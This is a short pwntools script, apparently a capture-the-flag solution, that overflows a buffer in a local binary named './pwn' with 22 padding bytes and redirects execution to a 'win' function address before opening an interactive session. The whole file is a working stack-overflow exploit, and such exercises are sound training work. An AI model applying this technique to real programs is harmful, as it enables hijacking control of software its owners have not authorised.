from pwn import *
offset = 22
win = 0x08048521

p = process('./pwn')
payload = b'a' * offset + p32(win)
p.sendline(payload)
p.interactive()
